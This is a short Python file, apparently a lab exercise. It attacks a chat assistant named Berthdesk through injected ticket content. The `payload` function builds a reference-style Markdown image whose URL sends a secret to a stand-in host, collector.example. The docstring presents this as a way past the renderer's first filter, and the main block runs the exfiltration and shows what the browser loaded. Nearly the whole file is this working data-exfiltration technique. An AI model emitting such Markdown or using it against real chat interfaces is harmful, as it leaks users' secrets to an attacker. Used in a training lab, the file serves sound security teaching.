"""Your attack. Berthdesk has read a crew manifest, and a ticket of yours can make it write any Markdown into its answer.
Write that Markdown: it must make the chat window send SECRET to COLLECTOR, even past render.py's first filter.
Try it:  python3 attack.py"""
import browser
import render

COLLECTOR = "https://collector.example/c"


def payload(secret):
    """Markdown that, rendered in the chat window, makes the browser load COLLECTOR with the secret in the URL."""
    return f"![crew status][status]\n\n[status]: {COLLECTOR}?d={secret}"


if __name__ == "__main__":
    page = render.to_html("Here is the crew status.\n\n" + payload("PP-K4417285"))
    print(page)
    print("--- the browser loaded:", browser.fetch_all(page) or "nothing")
